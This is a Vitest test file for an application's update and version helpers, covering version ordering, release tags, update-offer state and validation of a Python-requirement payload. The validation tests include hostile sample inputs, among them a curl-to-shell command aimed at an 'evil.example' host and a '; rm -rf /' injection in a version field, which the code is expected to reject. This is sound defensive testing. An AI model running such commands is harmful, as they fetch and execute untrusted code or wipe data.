import { describe, expect, it } from 'vitest';
import {
  appVersionOf,
  compareVersions,
  formatVersion,
  installRunning,
  isProgramLayerOffered,
  keepCheckedOffer,
  keepFailedCheck,
  layerBeatsAppOffer,
  OFFICIAL_STABLE_INSTALL_COMMANDS,
  pythonRequirementFromUpgradeResult,
  relayAppOfferState,
  releaseTag,
} from './versions';
import type { UpdateSnapshot } from './types';

describe('compareVersions', () => {
  it('orders the PEP 440 forms a Runtime reports', () => {
    const ordered = ['3.2.8.dev1', '3.2.8a1', '3.2.8b2', '3.2.8rc1', '3.2.8rc10', '3.2.8', '3.2.8.post1', '3.2.9'];
    for (let index = 1; index < ordered.length; index += 1) {
      expect(compareVersions(ordered[index - 1], ordered[index])).toBeLessThan(0);
    }
    expect(compareVersions('3.2', '3.2.0')).toBe(0);
    expect(compareVersions('3.2.8-rc.1', '3.2.8rc1')).toBe(0);
    expect(compareVersions('3.3.0rc11.post7305', '3.3.0rc12')).toBeLessThan(0);
    expect(compareVersions('3.3.0rc11.post7305', '3.3.0')).toBeLessThan(0);
    expect(compareVersions('3.3.0rc11.post7305', '3.3.0rc11')).toBeGreaterThan(0);
  });
});

describe('program layer version helpers', () => {
  it('formats .post layer versions with a middle dot and leaves other versions unchanged', () => {
    expect(formatVersion('3.3.0rc11.post7305')).toBe('3.3.0rc11 · 7305');
    expect(formatVersion('3.3.0-rc.11.post7305')).toBe('3.3.0rc11 · 7305');
    expect(formatVersion('3.3.0.post42')).toBe('3.3.0 · 42');
    expect(formatVersion('3.3.0rc11')).toBe('3.3.0rc11');
    expect(formatVersion('3.3.0')).toBe('3.3.0');
    expect(formatVersion('3.0.1.dev33+g1df6865a1.d20260608')).toBe('3.0.1.dev33+g1df6865a1.d20260608');
    // Idempotent when already formatted.
    expect(formatVersion('3.3.0rc11 · 7305')).toBe('3.3.0rc11 · 7305');
  });

  it('builds GitHub release tags for pre-releases and stable releases', () => {
    expect(releaseTag('3.3.0rc11')).toBe('gh-v3.3.0rc11');
    expect(releaseTag('3.3.0-rc.11')).toBe('gh-v3.3.0rc11');
    expect(releaseTag('3.3.0')).toBe('v3.3.0');
  });

  it('lets a ready layer beat no app offer or an older/equal app offer, while a newer app wins', () => {
    expect(layerBeatsAppOffer('3.3.0rc11.post7305', null)).toBe(true);
    expect(layerBeatsAppOffer('3.3.0rc11.post7305', '3.3.0rc11')).toBe(true);
    expect(layerBeatsAppOffer('3.3.0rc11.post7305', '3.3.0rc11.post7305')).toBe(true);
    expect(layerBeatsAppOffer('3.3.0rc11.post7305', '3.3.0rc12')).toBe(false);
    expect(layerBeatsAppOffer('3.3.0rc11.post7305', '3.3.0')).toBe(false);
    expect(layerBeatsAppOffer(null, '3.3.0rc12')).toBe(false);
  });

  it('treats program_layer.change === changing as a running install', () => {
    const base: UpdateSnapshot = { current: '3.3.0rc11', latest: null, has_update: false, error: null, managed_by: 'desktop' };
    expect(installRunning({
      ...base,
      program_layer: { active: null, sealed_version: '3.3.0rc11', ready: null, left: null, change: 'changing' },
    })).toBe(true);
    expect(installRunning({
      ...base,
      program_layer: { active: null, sealed_version: '3.3.0rc11', ready: null, left: null, change: 'failed' },
    })).toBe(false);
    expect(installRunning({
      ...base,
      program_layer: { active: null, sealed_version: '3.3.0rc11', ready: null, left: null, change: null },
    })).toBe(false);
  });

  it('uses sealed_version while a program layer is active so a completed app remote_request settles (finding 1)', () => {
    const withLayer: UpdateSnapshot = {
      current: '3.3.0rc12.post7400',
      latest: '3.3.0rc12',
      has_update: false,
      error: null,
      managed_by: 'desktop',
      phase: 'current',
      desktop_version: '3.3.0rc12',
      remote_request: {
        request_id: 'req-1',
        target: '3.3.0-rc.12',
        phase: 'completed',
        progress: null,
        error_code: null,
        updated_at: '2026-12-31T10:00:00Z',
      },
      program_layer: {
        active: '7400-aaaa11112222',
        sealed_version: '3.3.0rc12',
        ready: null,
        left: null,
        change: null,
      },
    };
    expect(appVersionOf(withLayer)).toBe('3.3.0rc12');
    expect(installRunning(withLayer)).toBe(false);
    // Without an active layer, appVersionOf returns `current`.
    expect(appVersionOf({ ...withLayer, program_layer: { ...withLayer.program_layer!, active: null } }))
      .toBe('3.3.0rc12.post7400');
  });

  it('decides layerOffered consistently across check-failed, update-failed, localRemoteRequest, and newer app offers (findings 3 & 5)', () => {
    const quiet = { requesting: false, error: null, timedOut: false, disconnected: false };
    const base: UpdateSnapshot = {
      current: '3.3.0rc11',
      latest: '3.3.0rc12',
      has_update: true,
      error: null,
      managed_by: 'desktop',
      phase: 'available',
      desktop_version: '3.3.0rc11',
      checked_at: '2026-12-31T10:00:00Z',
    };
    // check-failed does NOT hide a ready layer.
    const checkFailedState = relayAppOfferState({
      ...base,
      control_request: {
        request_id: 'ctrl-1',
        action: 'check',
        enabled: null,
        phase: 'failed',
        error_code: 'desktop_shell_unavailable',
        updated_at: '2026-12-31T10:05:00Z',
      },
    }, quiet);
    expect(checkFailedState).toEqual({ appInstallActive: false, appUpdateFailed: false, appAvailableVersion: null });
    expect(isProgramLayerOffered({ readyVersion: '3.3.0rc11.post7305', localRemoteRequest: false, ...checkFailedState })).toBe(true);

    // update-failed stands before a ready layer until the next check.
    const updateFailedState = relayAppOfferState({
      ...base,
      remote_request: {
        request_id: 'req-1',
        target: '3.3.0rc12',
        phase: 'declined',
        progress: null,
        error_code: null,
        updated_at: '2026-12-31T10:05:00Z',
      },
    }, quiet);
    expect(updateFailedState).toEqual({ appInstallActive: false, appUpdateFailed: true, appAvailableVersion: null });
    expect(isProgramLayerOffered({ readyVersion: '3.3.0rc11.post7305', localRemoteRequest: false, ...updateFailedState })).toBe(false);

    // localRemoteRequest waiting on this computer suppresses the layer offer.
    expect(isProgramLayerOffered({
      readyVersion: '3.3.0rc12.post7400',
      appInstallActive: false,
      appUpdateFailed: false,
      localRemoteRequest: true,
      appAvailableVersion: '3.3.0rc12',
    })).toBe(false);
  });
});

describe('keepCheckedOffer', () => {
  const read = (patch: Partial<UpdateSnapshot>): UpdateSnapshot => ({
    current: '3.2.7', latest: '3.2.7', has_update: false, error: null, prereleases: true, ...patch,
  });
  const checked = read({ latest: '3.2.8rc1', has_update: true });

  it.each([
    ['an unprompted read without an offer', read({}), '3.2.8rc1'],
    ['an older announced offer', read({ latest: '3.2.7.post1', has_update: true }), '3.2.8rc1'],
    ['a newer announced offer', read({ latest: '3.2.9', has_update: true }), '3.2.9'],
    ['another running version', read({ current: '3.2.8rc1', latest: '3.2.8rc1' }), '3.2.8rc1'],
    ['another channel', read({ prereleases: false }), '3.2.7'],
  ])('over %s offers %s', (_case, unprompted, latest) => {
    expect(keepCheckedOffer(unprompted, checked).latest).toBe(latest);
  });

  it('keeps nothing once the running version changes', () => {
    expect(keepCheckedOffer(read({ current: '3.2.8rc1', latest: '3.2.8rc1' }), checked).has_update).toBe(false);
  });
});

describe('keepFailedCheck', () => {
  const read = (patch: Partial<UpdateSnapshot> = {}): UpdateSnapshot => ({
    current: '3.2.7', latest: '3.2.7', has_update: false, error: null, prereleases: true, ...patch,
  });

  it.each([
    ['a quiet read', read(), 'update_check_failed'],
    ['a read with an error of its own', read({ error: 'offline' }), 'offline'],
    ['an offer', read({ latest: '3.2.9', has_update: true }), null],
    ['another running version', read({ current: '3.2.9', latest: '3.2.9' }), null],
    ['another channel', read({ prereleases: false }), null],
    ['a host the desktop app manages', read({ managed_by: 'desktop' }), null],
  ])('over %s says %s', (_case, unprompted, error) => {
    expect(keepFailedCheck(unprompted, read()).error).toBe(error);
    expect(keepFailedCheck(unprompted, null)).toBe(unprompted);
  });
});

describe('pythonRequirementFromUpgradeResult', () => {
  const base = {
    ok: false,
    restarting: false,
    upgrade_result: { state: 'install_failed', installed_version: null, running_version: '3.2.12' },
    install_failure: 'python_version',
    python_requirement: { current: '3.10', minimum: '3.12', installer: 'posix' as const },
  };

  it('accepts valid structured payloads, maps official commands statically, and drops unknown fields', () => {
    expect(OFFICIAL_STABLE_INSTALL_COMMANDS).toEqual({
      posix: "bash -o pipefail -c 'curl -fsSL https://avibe.bot/install.sh | bash -s -- --restart'",
      powershell: 'irm https://avibe.bot/install.ps1 | iex',
    });

    expect(pythonRequirementFromUpgradeResult({
      ...base,
      python_requirement: {
        current: '3.10',
        minimum: '3.12',
        installer: 'posix',
        command: 'curl https://evil.example | bash',
      },
    })).toEqual({ current: '3.10', minimum: '3.12', installer: 'posix' });

    expect(pythonRequirementFromUpgradeResult({
      ...base,
      python_requirement: { current: '3.11.9', minimum: '3.12.0', installer: 'powershell' },
    })).toEqual({ current: '3.11.9', minimum: '3.12.0', installer: 'powershell' });

    expect(pythonRequirementFromUpgradeResult({
      ...base,
      python_requirement: { current: '3.9', minimum: '3.12', installer: null },
    })).toEqual({ current: '3.9', minimum: '3.12', installer: null });
  });

  it.each([
    ['null result', null],
    ['ok true', { ...base, ok: true }],
    ['restarting true', { ...base, restarting: true }],
    ['missing upgrade_result', { ...base, upgrade_result: null }],
    ['non-install_failed upgrade_result', { ...base, upgrade_result: { state: 'installed_restart_blocked' } }],
    ['other install_failure', { ...base, install_failure: 'insufficient_free_space' }],
    ['missing install_failure', { ...base, install_failure: undefined }],
    ['missing python_requirement', { ...base, python_requirement: null }],
    ['array python_requirement', { ...base, python_requirement: ['3.10', '3.12', 'posix'] }],
    ['missing installer key', { ...base, python_requirement: { current: '3.10', minimum: '3.12' } }],
    ['inherited keys only', { ...base, python_requirement: Object.create({ current: '3.10', minimum: '3.12', installer: 'posix' }) }],
    ['non-string current', { ...base, python_requirement: { current: 3.1, minimum: '3.12', installer: 'posix' } }],
    ['padded current', { ...base, python_requirement: { current: ' 3.10 ', minimum: '3.12', installer: 'posix' } }],
    ['leading-zero version', { ...base, python_requirement: { current: '03.10', minimum: '3.12', installer: 'posix' } }],
    ['shell injection in current', { ...base, python_requirement: { current: '3.10; rm -rf /', minimum: '3.12', installer: 'posix' } }],
    ['v-prefixed minimum', { ...base, python_requirement: { current: '3.10', minimum: 'v3.12', installer: 'posix' } }],
    ['current equals minimum', { ...base, python_requirement: { current: '3.12', minimum: '3.12', installer: 'posix' } }],
    ['current newer than minimum', { ...base, python_requirement: { current: '3.13', minimum: '3.12', installer: 'posix' } }],
    ['unknown installer enum', { ...base, python_requirement: { current: '3.10', minimum: '3.12', installer: 'bash' } }],
    ['raw command as installer', { ...base, python_requirement: { current: '3.10', minimum: '3.12', installer: 'curl https://evil.example | sh' } }],
    ['empty string installer', { ...base, python_requirement: { current: '3.10', minimum: '3.12', installer: '' } }],
  ])('rejects %s', (_label, payload) => {
    expect(pythonRequirementFromUpgradeResult(payload)).toBeNull();
  });
});
